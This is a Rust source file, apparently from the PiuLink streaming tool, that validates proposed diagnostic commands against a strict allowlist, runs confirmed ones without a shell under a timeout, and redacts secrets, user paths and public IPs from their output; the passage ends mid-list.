use std::io::Read;
use std::os::windows::process::CommandExt;
use std::path::PathBuf;
use std::process::{Command, Stdio};
use std::sync::{mpsc, Arc, Mutex};
use std::time::{Duration, Instant};

use super::{CommandProposal, CommandRisk};

pub const MAX_COMMAND_BYTES: usize = 512;
pub const MAX_OUTPUT_BYTES: usize = 4096;
const MAX_STREAM_CAPTURE_BYTES: usize = 256 * 1024;
const CREATE_NO_WINDOW: u32 = 0x0800_0000;
const COMMAND_TIMEOUT: Duration = Duration::from_secs(20);
const READER_JOIN_GRACE_NORMAL: Duration = Duration::from_secs(2);
const READER_JOIN_GRACE_TIMEOUT: Duration = Duration::from_millis(500);

#[derive(Clone, Debug, PartialEq, Eq)]
struct AllowlistedCommand {
    program: PathBuf,
    args: Vec<String>,
}

fn system32_exe(name: &str) -> PathBuf {
    let sys_root = std::env::var_os("SystemRoot")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from(r"C:\Windows"));
    sys_root.join("System32").join(name)
}

fn resolve_piulink_host_exe() -> PathBuf {
    let pf = PathBuf::from(r"C:\Program Files\ATIPiu Labs\PiuLink Host\piulink-host.exe");
    if pf.is_file() {
        return pf;
    }
    if let Some(local) = std::env::var_os("LOCALAPPDATA").map(PathBuf::from) {
        let candidate = local
            .join("ATIPiu Labs")
            .join("PiuLink Host")
            .join("piulink-host.exe");
        if candidate.is_file() {
            return candidate;
        }
    }
    pf
}

fn resolve_piulink_cli_exe() -> PathBuf {
    if let Ok(cur) = std::env::current_exe() {
        if let Some(dir) = cur.parent() {
            let sibling = dir.join("piulink.exe");
            if sibling.is_file() {
                return sibling;
            }
        }
    }
    PathBuf::from("piulink.exe")
}

fn tokenize_single_line(command: &str) -> Result<Vec<String>, &'static str> {
    if command.trim().is_empty() {
        return Err("command must not be empty");
    }
    if command.len() > MAX_COMMAND_BYTES {
        return Err("command exceeds 512 bytes");
    }
    if command.contains('\r') || command.contains('\n') {
        return Err("command must be single-line");
    }
    if command.bytes().any(|b| b < 0x20 || b == 0x7f) {
        return Err("command must not contain control characters");
    }
    if command.contains("\u{1b}[") {
        return Err("command must not contain ANSI escape sequences");
    }
    for forbidden in [';', '|', '&', '>', '<', '$', '`', '{', '}', '(', ')'] {
        if command.contains(forbidden) {
            return Err("command contains forbidden shell metacharacter");
        }
    }

    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut quote: Option<char> = None;
    let mut in_token = false;
    for ch in command.chars() {
        match quote {
            Some(q) if ch == q => {
                quote = None;
            }
            Some(_) => {
                current.push(ch);
            }
            None if ch == '"' || ch == '\'' => {
                quote = Some(ch);
                in_token = true;
            }
            None if ch.is_ascii_whitespace() => {
                if in_token {
                    tokens.push(std::mem::take(&mut current));
                    in_token = false;
                }
            }
            None => {
                current.push(ch);
                in_token = true;
            }
        }
    }
    if quote.is_some() {
        return Err("command has unclosed quote");
    }
    if in_token {
        tokens.push(current);
    }
    if tokens.is_empty() {
        return Err("command must not be empty");
    }
    Ok(tokens)
}

fn is_safe_service_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 64
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.'))
}

fn is_safe_host_or_ip(host: &str) -> bool {
    !host.is_empty()
        && host.len() <= 253
        && !host.starts_with('-')
        && host
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b':' | b'-'))
}

fn is_safe_saved_host_selector(target: &str) -> bool {
    !target.is_empty()
        && target.len() <= 253
        && !target.starts_with('-')
        && !target.contains("://")
        && !target.contains(['/', '\\', '%', '?', '#'])
        && target
            .chars()
            .all(|c| c.is_alphanumeric() || matches!(c, '.' | ':' | '-' | '_' | ' ' | '[' | ']'))
}

fn parse_safe_prefs_set_options(opts: &[String]) -> Result<Vec<String>, &'static str> {
    if opts.is_empty() || opts.len() % 2 != 0 {
        return Err("prefs set requires --option value pairs");
    }
    let mut out = Vec::with_capacity(opts.len());
    let mut i = 0;
    while i < opts.len() {
        let flag = opts[i].as_str();
        let val = opts[i + 1].as_str();
        match flag {
            "--codec" => {
                if !matches!(
                    val.to_ascii_lowercase().as_str(),
                    "auto" | "h264" | "h.264" | "hevc" | "av1"
                ) {
                    return Err("invalid --codec value");
                }
            }
            "--hdr" | "--vsync" | "--clipboard" | "--desktop-mouse" | "--play-audio-on-host" => {
                if !matches!(val, "on" | "off") {
                    return Err("invalid toggle value (must be on or off)");
                }
            }
            "--auto-bitrate" => {
                if !matches!(val, "balanced" | "stable" | "quality") {
                    return Err("invalid --auto-bitrate preference");
                }
            }
            "--display-mode" => {
                if !matches!(val, "windowed" | "fullscreen" | "borderless") {
                    return Err("invalid --display-mode value");
                }
            }
            "--resolution" => {
                let valid = matches!(val, "match_client" | "match_host")
                    || val.split_once('x').is_some_and(|(w, h)| {
                        w.parse::<u32>().is_ok_and(|v| (320..=8192).contains(&v) && v % 2 == 0)
                            && h.parse::<u32>()
                                .is_ok_and(|v| (240..=8192).contains(&v) && v % 2 == 0)
                    });
                if !valid {
                    return Err("invalid --resolution value");
                }
            }
            "--fps" => {
                if !val.parse::<u16>().is_ok_and(|n| (15..=480).contains(&n)) {
                    return Err("invalid --fps value");
                }
            }
            "--bitrate" => {
                if !val
                    .parse::<u32>()
                    .is_ok_and(|n| (500..=500_000).contains(&n))
                {
                    return Err("invalid --bitrate value");
                }
            }
            "--audio" => {
                if !matches!(val, "stereo" | "5.1-surround" | "7.1-surround") {
                    return Err("invalid --audio value");
                }
            }
            _ => return Err("unsupported prefs set option"),
        }
        out.push(flag.to_string());
        out.push(val.to_string());
        i += 2;
    }
    Ok(out)
}

fn parse_optional_lines_and_json(rest: &[String], max_lines: u16) -> Result<Vec<String>, &'static str> {
    let mut out = Vec::new();
    let mut i = 0;
    while i < rest.len() {
        match rest[i].as_str() {
            "--json" => {
                out.push("--json".to_string());
                i += 1;
            }
            "--lines" => {
                let val = rest.get(i + 1).ok_or("missing --lines value")?;
                let n: u16 = val.parse().map_err(|_| "invalid --lines integer")?;
                if !(1..=max_lines).contains(&n) {
                    return Err("--lines out of range");
                }
                out.push("--lines".to_string());
                out.push(n.to_string());
                i += 2;
            }
            _ => return Err("unsupported diagnostic flag"),
        }
    }
    Ok(out)
}

fn parse_host_logs_flags(rest: &[String], max_lines: u16) -> Result<Vec<String>, &'static str> {
    let mut out = Vec::new();
    let mut i = 0;
    while i < rest.len() {
        match rest[i].as_str() {
            "--json" => {
                out.push("--json".to_string());
                i += 1;
            }
            "--lines" => {
                let val = rest.get(i + 1).ok_or("missing --lines value")?;
                let n: u16 = val.parse().map_err(|_| "invalid --lines integer")?;
                if !(1..=max_lines).contains(&n) {
                    return Err("--lines out of range");
                }
                out.push("--lines".to_string());
                out.push(n.to_string());
                i += 2;
            }
            "--source" => {
                let val = rest.get(i + 1).ok_or("missing --source value")?.to_ascii_lowercase();
                if !matches!(
                    val.as_str(),
                    "all" | "stream" | "host" | "prelogin" | "crash" | "recovery"
                ) {
                    return Err("unsupported --source value");
                }
                out.push("--source".to_string());
                out.push(val);
                i += 2;
            }
            "--level" => {
                let val = rest.get(i + 1).ok_or("missing --level value")?.to_ascii_lowercase();
                if !matches!(val.as_str(), "all" | "warn" | "warning" | "error") {
                    return Err("unsupported --level value");
                }
                out.push("--level".to_string());
                out.push(val);
                i += 2;
            }
            _ => return Err("unsupported host logs flag"),
        }
    }
    Ok(out)
}

fn strip_json_flag(args: &[String]) -> (Vec<String>, bool) {
    let mut filtered = Vec::with_capacity(args.len());
    let mut has_json = false;
    for a in args {
        if a == "--json" {
            has_json = true;
        } else {
            filtered.push(a.clone());
        }
    }
    (filtered, has_json)
}

fn parse_allowlisted_command(command: &str) -> Result<(AllowlistedCommand, CommandRisk), &'static str> {
    let tokens = tokenize_single_line(command)?;
    let cmd_token = tokens[0].trim();
    let args = &tokens[1..];
    let exe_name = std::path::Path::new(cmd_token)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(cmd_token)
        .to_ascii_lowercase();

    match exe_name.as_str() {
        "piulink-host" | "piulink-host.exe" => {
            let (clean_args, has_json) = strip_json_flag(args);
            let Some(raw_sub) = clean_args.first() else {
                return Err("piulink-host requires a subcommand");
            };
            let sub = raw_sub.to_ascii_lowercase();
            let rest = &clean_args[1..];
            let (mut tail, min_risk) = match sub.as_str() {
                "doctor" | "check" | "summary" => {
                    if rest.len() > 1 || (rest.len() == 1 && rest[0] != "--strict-exit") {
                        return Err("unsupported piulink-host flag");
                    }
                    (rest.to_vec(), CommandRisk::ReadOnly)
                }
                "status" | "port" | "version" | "--version" | "help" | "--help" => {
                    if !rest.is_empty() {
                        return Err("unsupported piulink-host flag");
                    }
                    (Vec::new(), CommandRisk::ReadOnly)
                }
                "lease" => {
                    if rest.len() > 1 {
                        return Err("too many lease arguments");
                    }
                    let action = rest.first().map(|s| s.to_ascii_lowercase()).unwrap_or_else(|| "status".to_string());
                    let risk = match action.as_str() {
                        "status" => CommandRisk::ReadOnly,
                        "reset" => CommandRisk::Service,
                        _ => return Err("unsupported lease action"),
                    };
                    (vec![action], risk)
                }
                "prefs" => {
                    if rest.is_empty() || (rest.len() == 1 && rest[0].eq_ignore_ascii_case("show")) {
                        (vec!["show".to_string()], CommandRisk::ReadOnly)
                    } else {
                        return Err("unsupported host prefs arguments");
                    }
                }
                "invite" => {
                    if rest.is_empty() || (rest.len() == 1 && rest[0].eq_ignore_ascii_case("status")) {
                        (vec!["status".to_string()], CommandRisk::ReadOnly)
                    } else {
                        return Err("unsupported host invite arguments");
                    }
                }
                "devices" => {
                    if rest.is_empty() || (rest.len() == 1 && rest[0].eq_ignore_ascii_case("list")) {
                        (vec!["list".to_string()], CommandRisk::ReadOnly)
                    } else {
                        return Err("unsupported host devices arguments");
                    }
                }
                "approvals" => {
                    if rest.is_empty() || (rest.len() == 1 && rest[0].eq_ignore_ascii_case("status")) {
                        (vec!["status".to_string()], CommandRisk::ReadOnly)
                    } else {
                        return Err("unsupported host approvals arguments");
                    }
                }
                "displays" | "stream-log" => {
                    (parse_optional_lines_and_json(rest, 300)?, CommandRisk::ReadOnly)
                }
                "logs" => (parse_host_logs_flags(rest, 300)?, CommandRisk::ReadOnly),
                "probe" => {
                    if rest.len() != 1 {
                        return Err("probe requires a single target");
                    }
                    let target = &rest[0];
                    if !is_safe_host_or_ip(target) {
                        return Err("invalid probe target");
                    }
                    (vec![target.clone()], CommandRisk::ReadOnly)
                }
                "vdev" => {
                    if rest.len() > 1 {
                        return Err("too many vdev arguments");
                    }
                    let action = rest.first().map(|s| s.to_ascii_lowercase()).unwrap_or_else(|| "status".to_string());
                    let risk = match action.as_str() {
                        "status" => CommandRisk::ReadOnly,
                        "create-vdd" | "disable-vdd" => CommandRisk::Service,
                        "install-vdd" | "install-mic" => CommandRisk::Config,
                        _ => return Err("unsupported vdev action"),
                    };
                    (vec![action], risk)
                }
                "service" => {
                    if rest.len() > 1 {
                        return Err("too many service arguments");
                    }
                    let action = rest.first().map(|s| s.to_ascii_lowercase()).unwrap_or_else(|| "status".to_string());
                    let risk = match action.as_str() {
                        "status" => CommandRisk::ReadOnly,
                        "start" | "stop" | "restart" | "refresh" => CommandRisk::Service,
                        _ => return Err("unsupported service action"),
                    };
                    (vec![action], risk)
                }
                "end-stream" | "repair-desktop" | "recover-windows" if rest.is_empty() => {
                    (Vec::new(), CommandRisk::Service)
                }
                "set-port" if rest.len() == 1 && !has_json => {
                    let val = &rest[0];
                    let valid = val.eq_ignore_ascii_case("default")
                        || val.parse::<u16>().is_ok_and(|p| (1024..=65514).contains(&p));
                    if !valid {
                        return Err("invalid set-port value");
                    }
                    (vec![val.clone()], CommandRisk::Config)
                }
                _ => return Err("unsupported piulink-host subcommand"),
            };
            if has_json {
                tail.push("--json".to_string());
            }
            let mut full_args = vec![sub];
            full_args.extend(tail);
            return Ok((
                AllowlistedCommand {
                    program: resolve_piulink_host_exe(),
                    args: full_args,
                },
                min_risk,
            ));
        }
        "piulink" | "piulink.exe" => {
            let (clean_args, has_json) = strip_json_flag(args);
            let Some(raw_sub) = clean_args.first() else {
                return Err("piulink requires a subcommand");
            };
            let sub = raw_sub.to_ascii_lowercase();
            let rest = &clean_args[1..];
            let (mut tail, min_risk) = match sub.as_str() {
                "status" | "diagnose" | "tunnel" | "stream-stats" | "hosts"
                | "discover" | "version" | "--version" => {
                    if !rest.is_empty() {
                        return Err("unsupported piulink flag");
                    }
                    (Vec::new(), CommandRisk::ReadOnly)
                }
                "doctor" => {
                    if rest.len() > 1 {
                        return Err("too many doctor arguments");
                    }
                    if let Some(flag) = rest.first() {
                        if flag != "--strict-exit" {
                            return Err("unsupported doctor flag");
                        }
                        (vec![flag.clone()], CommandRisk::ReadOnly)
                    } else {
                        (Vec::new(), CommandRisk::ReadOnly)
                    }
                }
                "routes" => {
                    let mut out = Vec::new();
                    let mut host_seen = false;
                    let mut probe_seen = false;
                    for tok in rest {
                        if tok == "--probe-all" {
                            if probe_seen {
                                return Err("duplicate --probe-all flag");
                            }
                            probe_seen = true;
                            out.push(tok.clone());
                        } else if !tok.starts_with('-') && !host_seen {
                            if !is_safe_saved_host_selector(tok) {
                                return Err("invalid routes host target");
                            }
                            host_seen = true;
                            out.push(tok.clone());
                        } else {
                            return Err("unsupported routes argument");
                        }
                    }
                    (out, CommandRisk::ReadOnly)
                }
                "prefs" => {
                    if rest.is_empty() {
                        (vec!["show".to_string()], CommandRisk::ReadOnly)
                    } else {
                        let action = rest[0].to_ascii_lowercase();
                        let action_rest = &rest[1..];
                        match action.as_str() {
                            "show" => {
                                if action_rest.len() > 1 {
                                    return Err("too many prefs show arguments");
                                }
                                let mut out = vec!["show".to_string()];
                                if let Some(target) = action_rest.first() {
                                    if !is_safe_saved_host_selector(target) {
                                        return Err("invalid prefs host target");
                                    }
                                    out.push(target.clone());
                                }
                                (out, CommandRisk::ReadOnly)
                            }
                            "reset" => {
                                if action_rest.len() != 1 || !is_safe_saved_host_selector(&action_rest[0]) {
                                    return Err("prefs reset requires a single saved host target");
                                }
                                (
                                    vec!["reset".to_string(), action_rest[0].clone()],
                                    CommandRisk::Config,
                                )
                            }
                            "set" => {
                                if action_rest.len() < 3 || !is_safe_saved_host_selector(&action_rest[0]) {
                                    return Err("prefs set requires a saved host target and stream options");
                                }
                                let mut out = vec!["set".to_string(), action_rest[0].clone()];
                                out.extend(parse_safe_prefs_set_options(&action_rest[1..])?);
                                (out, CommandRisk::Config)
                            }
                            _ => return Err("unsupported prefs subcommand"),
                        }
                    }
                }
                "qos-probe" => {
                    if rest.len() > 1 {
                        return Err("too many qos-probe arguments");
                    }
                    if let Some(target) = rest.first() {
                        if !is_safe_host_or_ip(target) {
                            return Err("invalid qos-probe target");
                        }
                        (vec![target.clone()], CommandRisk::ReadOnly)
                    } else {
                        (Vec::new(), CommandRisk::ReadOnly)
                    }
                }
                "bundle" => {
                    if rest.len() > 1 {
                        return Err("unsupported bundle arguments");
                    }
                    if let Some(flag) = rest.first() {
                        if !matches!(flag.as_str(), "--with-local-host" | "--no-local-host") {
                            return Err("unsupported bundle flag");
                        }
                        (vec![flag.clone()], CommandRisk::ReadOnly)
                    } else {
                        (Vec::new(), CommandRisk::ReadOnly)
                    }
                }
                "hud-log" | "trace-log" | "logs" => {
                    (parse_optional_lines_and_json(rest, 200)?, CommandRisk::ReadOnly)
                }
                "probe" | "apps" | "displays" => {
                    if rest.len() != 1 {
                        return Err("subcommand requires a single host target");
                    }
                    let target = &rest[0];
                    if !is_safe_host_or_ip(target) {
                        return Err("invalid host target");
                    }
                    (vec![target.clone()], CommandRisk::ReadOnly)
                }
                "trace" => {
                    if rest.len() > 1 {
                        return Err("unsupported trace flag");
                    }
                    let mode = rest.first().map(String::as_str).unwrap_or("status");
                    let risk = match mode {
                        "status" => CommandRisk::ReadOnly,
                        "on" | "off" | "clear" => CommandRisk::Config,
                        _ => return Err("unsupported trace mode"),
                    };
                    (rest.to_vec(), risk)
                }
                "skill" => {
                    if rest.len() > 1 {
                        return Err("unsupported skill arguments");
                    }
                    let action = rest.first().map(String::as_str).unwrap_or("status");
                    match action {
                        "show" | "status" => (rest.to_vec(), CommandRisk::ReadOnly),
                        "install" => (rest.to_vec(), CommandRisk::Config),
                        _ => return Err("unsupported skill arguments"),
                    }
                }
                _ => return Err("unsupported piulink subcommand"),
            };
            if has_json {
                tail.push("--json".to_string());
            }
            let mut full_args = vec![sub];
            full_args.extend(tail);
            return Ok((
                AllowlistedCommand {
                    program: resolve_piulink_cli_exe(),
                    args: full_args,
                },
                min_risk,
            ));
        }
        "netstat" | "netstat.exe" => {
            if args.len() > 3 {
                return Err("too many netstat arguments");
            }
            let mut out_args = Vec::with_capacity(args.len().max(1));
            if args.is_empty() {
                out_args.push("-ano".to_string());
            } else {
                for a in args {
                    let lower = a.to_ascii_lowercase();
                    if !matches!(
                        lower.as_str(),
                        "-a" | "-n" | "-o" | "-an" | "-ao" | "-no" | "-ano" | "-s" | "-e"
                    ) {
                        return Err("unsupported netstat flag");
                    }
                    out_args.push(lower);
                }
            }
            Ok((AllowlistedCommand {
                program: system32_exe("netstat.exe"),
                args: out_args,
            }, CommandRisk::ReadOnly))
        }
        "ipconfig" | "ipconfig.exe" => {
            if args.len() > 1 {
                return Err("too many ipconfig arguments");
            }
            let mut out_args = Vec::new();
            if let Some(flag) = args.first() {
                let lower = flag.to_ascii_lowercase();
                if !matches!(lower.as_str(), "/all" | "/displaydns") {
                    return Err("unsupported ipconfig flag");
                }
                out_args.push(lower);
            }
            Ok((AllowlistedCommand {
                program: system32_exe("ipconfig.exe"),
                args: out_args,
            }, CommandRisk::ReadOnly))
        }
        "sc" | "sc.exe" => {
            if args.len() != 2 {
                return Err("sc requires subcommand and service name");
            }
            let sub = args[0].to_ascii_lowercase();
            if !matches!(sub.as_str(), "query" | "qc") {
                return Err("only read-only sc query/qc subcommands are allowed");
            }
            if !is_safe_service_name(&args[1]) {
                return Err("invalid service name");
            }
            Ok((AllowlistedCommand {
                program: system32_exe("sc.exe"),
                args: vec![sub, args[1].clone()],
            }, CommandRisk::ReadOnly))
        }
        "get-service" => {
            // Translate read-only `Get-Service <name> [-ErrorAction SilentlyContinue]` directly to `sc.exe query <name>` without invoking PowerShell.
            let mut service: Option<String> = None;
            let mut i = 0;
            while i < args.len() {
                let tok = &args[i];
                if tok.eq_ignore_ascii_case("-erroraction") {
                    let Some(val) = args.get(i + 1) else {
                        return Err("missing -ErrorAction value");
                    };
                    if !val.eq_ignore_ascii_case("silentlycontinue") {
                        return Err("unsupported -ErrorAction value");
                    }
                    i += 2;
                    continue;
                }
                if tok.starts_with('-') || service.is_some() {
                    return Err("unsupported Get-Service arguments");
                }
                if !is_safe_service_name(tok) {
                    return Err("invalid service name");
                }
                service = Some(tok.clone());
                i += 1;
            }
            let svc = service.ok_or("Get-Service requires a service name")?;
            Ok((AllowlistedCommand {
                program: system32_exe("sc.exe"),
                args: vec!["query".to_string(), svc],
            }, CommandRisk::ReadOnly))
        }
        "tasklist" | "tasklist.exe" => {
            if args.len() > 2 {
                return Err("too many tasklist arguments");
            }
            let mut out_args = Vec::new();
            for a in args {
                if !matches!(a.to_ascii_lowercase().as_str(), "/v" | "/svc") {
                    return Err("unsupported tasklist flag");
                }
                out_args.push(a.clone());
            }
            Ok((AllowlistedCommand {
                program: system32_exe("tasklist.exe"),
                args: out_args,
            }, CommandRisk::ReadOnly))
        }
        "ping" | "ping.exe" => {
            let mut count: u8 = 4;
            let mut ip_ver: Option<&str> = None;
            let mut host: Option<String> = None;
            let mut i = 0;
            while i < args.len() {
                match args[i].as_str() {
                    "-n" => {
                        let val = args.get(i + 1).ok_or("missing -n count")?;
                        let n: u8 = val.parse().map_err(|_| "invalid ping count")?;
                        if !(1..=4).contains(&n) {
                            return Err("ping count must be 1..=4");
                        }
                        count = n;
                        i += 2;
                    }
                    "-4" => {
                        ip_ver = Some("-4");
                        i += 1;
                    }
                    "-6" => {
                        ip_ver = Some("-6");
                        i += 1;
                    }
                    tok if !tok.starts_with('-') && host.is_none() => {
                        if !is_safe_host_or_ip(tok) {
                            return Err("invalid ping target");
                        }
                        host = Some(tok.to_string());
                        i += 1;
                    }
                    _ => return Err("unsupported ping argument"),
                }
            }
            let target = host.ok_or("ping requires a target host")?;
            let mut out_args = Vec::new();
            if let Some(v) = ip_ver {
                out_args.push(v.to_string());
            }
            out_args.push("-n".to_string());
            out_args.push(count.to_string());
            out_args.push(target);
            Ok((AllowlistedCommand {
                program: system32_exe("ping.exe"),
                args: out_args,
            }, CommandRisk::ReadOnly))
        }
        "nslookup" | "nslookup.exe" => {
            if args.len() != 1 || !is_safe_host_or_ip(&args[0]) {
                return Err("nslookup requires a single valid hostname or IP");
            }
            Ok((AllowlistedCommand {
                program: system32_exe("nslookup.exe"),
                args: vec![args[0].clone()],
            }, CommandRisk::ReadOnly))
        }
        "arp" | "arp.exe" => {
            if args != ["-a"] {
                return Err("arp only allows -a");
            }
            Ok((AllowlistedCommand {
                program: system32_exe("arp.exe"),
                args: vec!["-a".to_string()],
            }, CommandRisk::ReadOnly))
        }
        "route" | "route.exe" => {
            if args.len() != 1 || !args[0].eq_ignore_ascii_case("print") {
                return Err("route only allows print");
            }
            Ok((AllowlistedCommand {
                program: system32_exe("route.exe"),
                args: vec!["print".to_string()],
            }, CommandRisk::ReadOnly))
        }
        _ => Err("command is not in the diagnostic allowlist"),
    }
}

/// 严格校验单行排障命令：拒绝所有 shell 元字符与非白名单可执行文件。
pub fn validate_single_line_command(command: &str) -> Result<CommandRisk, &'static str> {
    parse_allowlisted_command(command).map(|(_, min_risk)| min_risk)
}

/// 校验并归一化命令建议（单行白名单校验 + 非空说明 + 强制风险下界抬升）。
pub fn validate_command_proposal(proposal: &mut CommandProposal) -> Result<(), &'static str> {
    let min_risk = validate_single_line_command(&proposal.cmd)?;
    if proposal.explanation.trim().is_empty() {
        return Err("command explanation must not be empty");
    }
    if proposal.risk < min_risk {
        proposal.risk = min_risk;
    }
    Ok(())
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct CommandExecutionResult {
    pub exit_code: i32,
    pub timed_out: bool,
    pub sanitized_output: String,
}

fn spawn_bounded_pipe_reader<R: Read + Send + 'static>(
    mut reader: R,
    max_bytes: usize,
) -> (Arc<Mutex<Vec<u8>>>, mpsc::Receiver<()>) {
    let captured = Arc::new(Mutex::new(Vec::new()));
    let captured_clone = Arc::clone(&captured);
    let (done_tx, done_rx) = mpsc::channel();
    std::thread::spawn(move || {
        let mut buf = [0u8; 8192];
        loop {
            match reader.read(&mut buf) {
                Ok(0) => break,
                Ok(n) => {
                    if let Ok(mut guard) = captured_clone.lock() {
                        if guard.len() < max_bytes {
                            let take = n.min(max_bytes - guard.len());
                            guard.extend_from_slice(&buf[..take]);
                        }
                    }
                }
                Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
                Err(_) => break,
            }
        }
        let _ = done_tx.send(());
    });
    (captured, done_rx)
}

fn kill_process_tree(pid: u32) {
    let _ = Command::new("taskkill.exe")
        .args(["/PID", &pid.to_string(), "/T", "/F"])
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .creation_flags(CREATE_NO_WINDOW)
        .status();
}

/// 在用户明确点击确认/回车后，于用户本机直接执行白名单只读诊断命令（不经由任何 shell/PowerShell 拼接）。
/// 输出会立即脱敏并截断至 MAX_OUTPUT_BYTES。
pub fn execute_confirmed_command(command: &str) -> Result<CommandExecutionResult, String> {
    execute_confirmed_command_with_timeout(command, COMMAND_TIMEOUT)
}

fn execute_confirmed_command_with_timeout(
    command: &str,
    timeout: Duration,
) -> Result<CommandExecutionResult, String> {
    let (spec, _) = parse_allowlisted_command(command).map_err(|e| format!("命令校验未通过：{e}"))?;
    execute_allowlisted_spec(&spec, timeout)
}

fn execute_allowlisted_spec(
    spec: &AllowlistedCommand,
    timeout: Duration,
) -> Result<CommandExecutionResult, String> {
    let mut child = Command::new(&spec.program)
        .args(&spec.args)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .creation_flags(CREATE_NO_WINDOW)
        .spawn()
        .map_err(|e| format!("启动本机诊断程序失败：{e}"))?;

    let stdout_pipe = child
        .stdout
        .take()
        .ok_or_else(|| "无法接管 PowerShell 标准输出管道".to_string())?;
    let stderr_pipe = child
        .stderr
        .take()
        .ok_or_else(|| "无法接管 PowerShell 标准错误管道".to_string())?;

    let (stdout_buf, stdout_done) =
        spawn_bounded_pipe_reader(stdout_pipe, MAX_STREAM_CAPTURE_BYTES);
    let (stderr_buf, stderr_done) =
        spawn_bounded_pipe_reader(stderr_pipe, MAX_STREAM_CAPTURE_BYTES);

    let started = Instant::now();
    let mut timed_out = false;
    let status = loop {
        match child.try_wait() {
            Ok(Some(st)) => break Some(st),
            Ok(None) => {
                if started.elapsed() >= timeout {
                    timed_out = true;
                    kill_process_tree(child.id());
                    let _ = child.kill();
                    let _ = child.wait();
                    break None;
                }
                std::thread::sleep(Duration::from_millis(25));
            }
            Err(e) => {
                kill_process_tree(child.id());
                let _ = child.kill();
                let _ = child.wait();
                return Err(format!("等待命令执行失败：{e}"));
            }
        }
    };

    let grace = if timed_out {
        READER_JOIN_GRACE_TIMEOUT
    } else {
        READER_JOIN_GRACE_NORMAL
    };
    let drain_deadline = Instant::now() + grace;
    let _ = stdout_done.recv_timeout(drain_deadline.saturating_duration_since(Instant::now()));
    let _ = stderr_done.recv_timeout(drain_deadline.saturating_duration_since(Instant::now()));

    let stdout_bytes = stdout_buf.lock().map(|g| g.clone()).unwrap_or_default();
    let stderr_bytes = stderr_buf.lock().map(|g| g.clone()).unwrap_or_default();

    let mut combined = String::new();
    let stdout = String::from_utf8_lossy(&stdout_bytes);
    let stderr = String::from_utf8_lossy(&stderr_bytes);
    if !stdout.trim().is_empty() {
        combined.push_str(stdout.trim_end());
    }
    if !stderr.trim().is_empty() {
        if !combined.is_empty() {
            combined.push_str("\n[stderr]\n");
        }
        combined.push_str(stderr.trim_end());
    }
    if timed_out {
        if !combined.is_empty() {
            combined.push('\n');
        }
        combined.push_str(&format!(
            "[执行超时：超过 {} 秒已自动中止]",
            timeout.as_secs().max(1)
        ));
    }
    if combined.trim().is_empty() {
        combined.push_str("(命令已执行，无标准输出)");
    }

    let exit_code = status
        .and_then(|s| s.code())
        .unwrap_or(if timed_out { -1 } else { 1 });
    Ok(CommandExecutionResult {
        exit_code,
        timed_out,
        sanitized_output: sanitize_and_truncate_output(&combined, MAX_OUTPUT_BYTES),
    })
}

/// 脱敏输出（用户名路径、密钥/Token/PEM 字段、公网 IPv4/IPv6）并智能截断（优先保留错误行 + 末尾）。
pub fn sanitize_and_truncate_output(raw: &str, max_bytes: usize) -> String {
    let mut text = strip_ansi_sequences(raw);
    text = redact_pem_blocks(&text);
    text = redact_windows_user_paths(&text);
    text = redact_secrets(&text);
    text = redact_public_ipv4(&text);
    text = redact_public_ipv6(&text);
    truncate_keeping_priority_lines(&text, max_bytes)
}

fn redact_pem_blocks(input: &str) -> String {
    let mut s = input.to_string();
    loop {
        let lower = s.to_ascii_lowercase();
        let Some(begin) = lower.find("-----begin ") else {
            break;
        };
        let end_span = if let Some(rel_end) = lower[begin..].find("-----end ") {
            let after_end = begin + rel_end + "-----end ".len();
            if let Some(close) = lower[after_end..].find("-----") {
                after_end + close + 5
            } else {
                s.len()
            }
        } else {
            s[begin..]
                .find('\n')
                .map(|nl| begin + nl)
                .unwrap_or(s.len())
        };
        s.replace_range(begin..end_span, "<REDACTED>");
    }
    s
}

fn strip_ansi_sequences(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut chars = input.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\u{1b}' && chars.peek() == Some(&'[') {
            chars.next();
            for next in chars.by_ref() {
                if ('@'..='~').contains(&next) {
                    break;
                }
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn redact_windows_user_paths(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let rest = &input[i..];
        let lower_prefix = rest.get(..8).map(|s| s.to_ascii_lowercase());
        if matches!(lower_prefix.as_deref(), Some(":\\users\\") | Some(":/users/")) && i >= 1 {
            // Append `:\Users\`
            out.push_str(&rest[..8]);
            i += 8;
            // Match username segment: allow spaces inside username (e.g. `John Doe\AppData`)
            // when followed by `\` or `/` on the same line without crossing quotes or `:`.
            let start = i;
            let mut scan = i;
            let mut spaces = 0usize;
            let mut slash_after_space = None;
            while scan < bytes.len() && scan - start <= 64 {
                let b = bytes[scan];
                if b == b'\\' || b == b'/' {
                    if scan > start && bytes[scan - 1] != b' ' {
                        slash_after_space = Some(scan);
                    }
                    break;
                }
                if matches!(b, b'\r' | b'\n' | b'\t' | b'"' | b'\'' | b':' | b'<' | b'>') {
                    break;
                }
                if b == b' ' {
                    if scan == start
                        || spaces >= 3
                        || scan + 1 >= bytes.len()
                        || matches!(bytes[scan + 1], b' ' | b'\\' | b'/' | b'"' | b'\'')
                    {
                        break;
                    }
                    spaces += 1;
                }
                scan += 1;
            }
            if let Some(slash_idx) = slash_after_space {
                i = slash_idx;
            } else {
                while i < bytes.len() {
                    let b = bytes[i];
                    if b == b'\\' || b == b'/' || b.is_ascii_whitespace() || b == b'"' || b == b'\'' {
                        break;
                    }
                    i += 1;
                }
            }
            if i > start {
                out.push_str("<USER>");
            }
            continue;
        }
        if let Some(ch) = rest.chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }
    out
}

fn redact_secrets(input: &str) -> String {
    const SENSITIVE_KEYS: &[&str] = &[
        "x-piulink-token",
